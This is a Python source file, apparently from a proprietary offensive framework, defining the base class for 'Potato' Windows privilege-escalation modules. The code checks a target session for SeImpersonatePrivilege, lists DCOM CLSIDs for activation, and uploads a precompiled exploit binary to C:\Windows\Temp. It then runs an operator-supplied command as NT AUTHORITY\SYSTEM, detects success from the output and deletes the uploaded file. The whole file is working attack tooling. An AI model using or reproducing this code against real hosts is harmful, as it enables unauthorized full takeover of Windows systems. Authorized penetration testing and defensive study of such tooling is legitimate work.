"""
winxploit.modules.escalation.potato.base - Potato Module Base Class
====================================================================

Provides :class:`PotatoModuleBase`, the abstract base class that all
individual Potato privilege-escalation modules inherit from.  This class
implements the common option registration, privilege verification,
binary upload/execution flow, and cleanup logic shared across the entire
Potato family.

Subclasses only need to:

1. Populate module metadata (name, description, references, etc.).
2. Override :meth:`_build_command_args` to produce variant-specific CLI
   arguments.
3. Optionally override :meth:`check` for variant-specific precondition
   checks.

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

import abc
from datetime import UTC, datetime
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OptionType,
    RequiredAccess,
)
from winxploit.core.module_result import (
    Artifact,
    ArtifactAction,
    ArtifactType,
    CheckResult,
    ModuleResult,
)

# ---------------------------------------------------------------------------
# Well-known DCOM CLSIDs usable with Potato variants
# ---------------------------------------------------------------------------

DEFAULT_CLSIDS: dict[str, str] = {
    "BITS": "{4991d34b-80a1-4291-83b6-3328366b9097}",
    "MSDTC": "{1BE1F766-5536-11D1-B726-00C04FB926AF}",
    "WuauServ": "{e60687f7-01a1-40aa-86ac-db1cbf673334}",
    "SearchIndexer": "{9AC9D40D-1B64-443F-A500-3D5E2C13B48E}",
    "COMActivator": "{854A20FB-2D44-457D-992F-EF13785D2B51}",
    "TrustedInstaller": "{752073A1-23F2-4396-85F0-8FDB879ED0ED}",
}


# ---------------------------------------------------------------------------
# PotatoModuleBase
# ---------------------------------------------------------------------------


class PotatoModuleBase(BaseModule, abc.ABC):
    """Abstract base for all Potato privilege-escalation modules.

    Provides common option registration, privilege checking, binary
    upload/execution, and cleanup workflows.  Subclasses implement
    variant-specific argument building via :meth:`_build_command_args`.

    Class attributes that subclasses **must** set:

    * ``variant_name`` -- short identifier for the binary manager
      (e.g. ``"god_potato"``).
    * ``variant_binary`` -- filename of the pre-compiled binary
      (e.g. ``"GodPotato-NET4.exe"``).
    * ``affected_os`` -- list of OS version strings this variant supports.
    """

    # -- Subclass-provided attributes (override in each variant) -----------

    variant_name: str = ""
    variant_binary: str = ""
    affected_os: list[str] = []

    # -- Shared defaults ---------------------------------------------------

    mitre_attack: list[str] = ["T1134.001"]
    target_os: list[str] = ["Windows"]
    required_access: str = RequiredAccess.LOCAL_SHELL
    cleanup_supported: bool = True
    opsec_artifacts: list[str] = [
        "Binary upload to target filesystem",
        "Process creation (Potato executable)",
    ]

    def __init__(self) -> None:
        self._uploaded_path: str | None = None
        self._artifacts: list[Artifact] = []
        super().__init__()

    # ------------------------------------------------------------------
    # Option registration (common across all variants)
    # ------------------------------------------------------------------

    def _register_options(self) -> None:
        """Register options shared by all Potato variants.

        Subclasses should call ``super()._register_options()`` and then
        register any additional variant-specific options.
        """
        self.register_option(
            name="SESSION",
            description="Session ID to use for execution",
            option_type=OptionType.INTEGER,
            required=True,
        )
        self.register_option(
            name="COMMAND",
            description="Command to execute as NT AUTHORITY\\SYSTEM",
            option_type=OptionType.STRING,
            required=True,
            default="whoami",
        )
        self.register_option(
            name="LISTENER_PORT",
            description="Local listener port for token capture",
            option_type=OptionType.PORT,
            required=False,
            default=9999,
        )
        self.register_option(
            name="CLSID",
            description="DCOM CLSID for activation (variant-specific)",
            option_type=OptionType.STRING,
            required=False,
            default=DEFAULT_CLSIDS["BITS"],
        )
        self.register_option(
            name="TIMEOUT",
            description="Execution timeout in seconds",
            option_type=OptionType.INTEGER,
            required=False,
            default=60,
        )
        self.register_option(
            name="UPLOAD_DIR",
            description="Remote directory for binary upload",
            option_type=OptionType.PATH,
            required=False,
            default="C:\\Windows\\Temp",
        )
        self.register_option(
            name="BINARY_PATH",
            description="Override: path to a custom binary on the attacker system",
            option_type=OptionType.PATH,
            required=False,
        )

    # ------------------------------------------------------------------
    # Privilege check (shared)
    # ------------------------------------------------------------------

    async def check(self, session: Any) -> CheckResult:
        """Verify that the target has the required token privileges.

        This common check queries ``whoami /priv`` and looks for
        ``SeImpersonatePrivilege`` or ``SeAssignPrimaryTokenPrivilege``.
        Variants with additional requirements should override and extend.
        """
        try:
            stdout, _, rc = await self._exec(session, "whoami /priv")
            if rc != 0 or not stdout:
                return CheckResult.not_vulnerable(
                    details="Unable to enumerate token privileges",
                )

            has_impersonate = "SeImpersonatePrivilege" in stdout
            has_assign = "SeAssignPrimaryTokenPrivilege" in stdout

            # Check enabled state
            impersonate_enabled = False
            assign_enabled = False
            for line in stdout.splitlines():
                if "SeImpersonatePrivilege" in line and "Enabled" in line:
                    impersonate_enabled = True
                if "SeAssignPrimaryTokenPrivilege" in line and "Enabled" in line:
                    assign_enabled = True

            if impersonate_enabled or assign_enabled:
                details_parts: list[str] = []
                if impersonate_enabled:
                    details_parts.append("SeImpersonatePrivilege (Enabled)")
                if assign_enabled:
                    details_parts.append("SeAssignPrimaryTokenPrivilege (Enabled)")
                return CheckResult.likely_vulnerable(
                    confidence=0.85,
                    details=(
                        f"Required privilege(s) present: "
                        f"{', '.join(details_parts)}.  "
                        f"Variant: {self.variant_name}"
                    ),
                )

            if has_impersonate or has_assign:
                return CheckResult.likely_vulnerable(
                    confidence=0.50,
                    details=(
                        "Required privilege(s) present but may be disabled.  "
                        "Token manipulation may be needed."
                    ),
                )

            return CheckResult.not_vulnerable(
                details=(
                    "Neither SeImpersonatePrivilege nor "
                    "SeAssignPrimaryTokenPrivilege found in current token"
                ),
            )

        except Exception as exc:
            return CheckResult.not_vulnerable(
                details=f"Privilege check failed: {exc}",
            )

    # ------------------------------------------------------------------
    # Main execution flow
    # ------------------------------------------------------------------

    async def run(self, session: Any) -> ModuleResult:
        """Execute the Potato variant against the target.

        The common flow is:

        1. Validate options.
        2. Upload the variant binary to the target.
        3. Build variant-specific command-line arguments.
        4. Execute the binary on the target.
        5. Parse output and report the result.
        """
        start_time = datetime.now(UTC)
        output_lines: list[str] = []
        self._artifacts = []

        output_lines.append(f"[*] {self.name} -- Potato Privilege Escalation")
        output_lines.append(f"[*] Variant: {self.variant_name}")
        output_lines.append("")

        # --- 1. Validate ---
        errors = self.validate_options()
        if errors:
            return ModuleResult.failure(
                error=f"Option validation failed: {'; '.join(errors)}",
            )

        command = self.get_option("COMMAND")
        upload_dir = self.get_option("UPLOAD_DIR")
        self.get_option("TIMEOUT")

        # --- 2. Upload binary ---
        output_lines.append("[*] Uploading exploit binary...")
        try:
            remote_path = await self._upload_binary(session, upload_dir)
            self._uploaded_path = remote_path
            output_lines.append(f"[+] Binary uploaded to: {remote_path}")
        except Exception as exc:
            return ModuleResult.failure(
                error=f"Binary upload failed: {exc}",
                output="\n".join(output_lines),
            )

        # --- 3. Build arguments ---
        try:
            cmd_args = self._build_command_args()
            full_command = f'"{remote_path}" {cmd_args}'
            output_lines.append(f"[*] Executing: {full_command}")
            output_lines.append("")
        except Exception as exc:
            return ModuleResult.failure(
                error=f"Failed to build command arguments: {exc}",
                output="\n".join(output_lines),
            )

        # --- 4. Execute ---
        try:
            stdout, stderr, rc = await self._exec(session, full_command)

            output_lines.append("[*] --- Exploit Output ---")
            if stdout:
                for line in stdout.splitlines():
                    output_lines.append(f"    {line}")
            if stderr:
                output_lines.append("[*] --- Stderr ---")
                for line in stderr.splitlines():
                    output_lines.append(f"    {line}")
            output_lines.append("[*] --- End Output ---")
            output_lines.append("")

        except Exception as exc:
            return ModuleResult.failure(
                error=f"Execution failed: {exc}",
                output="\n".join(output_lines),
            )

        # --- 5. Evaluate result ---
        end_time = datetime.now(UTC)
        success = self._evaluate_output(stdout, stderr, rc)

        if success:
            output_lines.append(
                "[+] SUCCESS: Command executed as SYSTEM"
            )
            output_lines.append(f"[+] Command: {command}")
            return ModuleResult.ok(
                output="\n".join(output_lines),
                structured_data={
                    "variant": self.variant_name,
                    "command": command,
                    "remote_binary": remote_path,
                    "stdout": stdout,
                    "stderr": stderr,
                    "return_code": rc,
                },
                artifacts_created=list(self._artifacts),
                mitre_techniques_used=["T1134.001"],
                start_time=start_time,
                end_time=end_time,
            )
        else:
            output_lines.append("[-] FAILED: Privilege escalation did not succeed")
            return ModuleResult.failure(
                error="Exploitation did not produce expected SYSTEM-level output",
                output="\n".join(output_lines),
            )

    # ------------------------------------------------------------------
    # Cleanup
    # ------------------------------------------------------------------

    async def cleanup(self, session: Any) -> bool:
        """Remove the uploaded Potato binary from the target."""
        if not self._uploaded_path:
            return True

        try:
            stdout, _, rc = await self._exec(
                session, f'del /f /q "{self._uploaded_path}"'
            )
            if rc == 0:
                for artifact in self._artifacts:
                    if artifact.path == self._uploaded_path:
                        artifact.cleanup_status = "cleaned"
                self._uploaded_path = None
                return True
            return False
        except Exception:
            return False

    # ------------------------------------------------------------------
    # Abstract method for subclasses
    # ------------------------------------------------------------------

    @abc.abstractmethod
    def _build_command_args(self) -> str:
        """Build the variant-specific command-line arguments.

        Returns:
            A string of CLI arguments to append after the binary path.
            The ``COMMAND`` option value should be embedded within these
            arguments as appropriate for the variant.
        """
        ...

    # ------------------------------------------------------------------
    # Internal helpers
    # ------------------------------------------------------------------

    async def _exec(self, session: Any, command: str) -> tuple[str, str, int]:
        """Execute a command on the target session.

        Handles both ``CommandResult`` objects and bare string returns.
        """
        result = await session.execute(command)
        if hasattr(result, "stdout"):
            return (
                result.stdout or "",
                getattr(result, "stderr", "") or "",
                getattr(result, "return_code", 0),
            )
        return (str(result) if result else "", "", 0)

    async def _upload_binary(self, session: Any, upload_dir: str) -> str:
        """Upload the variant binary to the target.

        Uses the ``BINARY_PATH`` option if set, otherwise falls back to
        the :class:`BinaryManager` cache.

        Returns:
            The remote filesystem path where the binary was placed.

        Raises:
            FileNotFoundError: If the local binary cannot be found.
            RuntimeError: If the upload operation fails.
        """
        custom_path = self.get_option("BINARY_PATH")

        if custom_path:
            local_path = custom_path
        else:
            from winxploit.modules.escalation.potato.binary_manager import (
                BinaryManager,
            )
            manager = BinaryManager()
            local_path = manager.get_binary(self.variant_name)
            if local_path is None:
                raise FileNotFoundError(
                    f"Binary for variant '{self.variant_name}' not found.  "
                    f"Place it in {manager.cache_dir} or set BINARY_PATH."
                )

        # Determine remote path
        remote_filename = self.variant_binary or self.variant_name + ".exe"
        remote_path = f"{upload_dir}\\{remote_filename}"

        # Perform upload
        uploaded = await session.upload(local_path, remote_path)
        if not uploaded:
            raise RuntimeError(
                f"Upload failed: {local_path} -> {remote_path}"
            )

        # Record artifact
        self._artifacts.append(
            Artifact(
                artifact_type=ArtifactType.FILE,
                path=remote_path,
                action=ArtifactAction.UPLOADED,
                cleanup_command=f'del /f /q "{remote_path}"',
                description=f"Potato variant binary ({self.variant_name})",
            )
        )

        return remote_path

    @staticmethod
    def _evaluate_output(stdout: str, stderr: str, rc: int) -> bool:
        """Heuristically determine whether the exploit succeeded.

        Looks for common success indicators in the combined output such
        as references to ``nt authority\\system``, ``whoami`` results,
        or explicit success messages from the Potato binary.
        """
        combined = (stdout + "\n" + stderr).lower()
        success_indicators = [
            "nt authority\\system",
            "nt authority/system",
            "nt-autorität\\system",
            "[+] success",
            "[+] command executed",
            "impersonation successful",
            "token impersonation",
            "running as system",
        ]
        return any(indicator in combined for indicator in success_indicators)
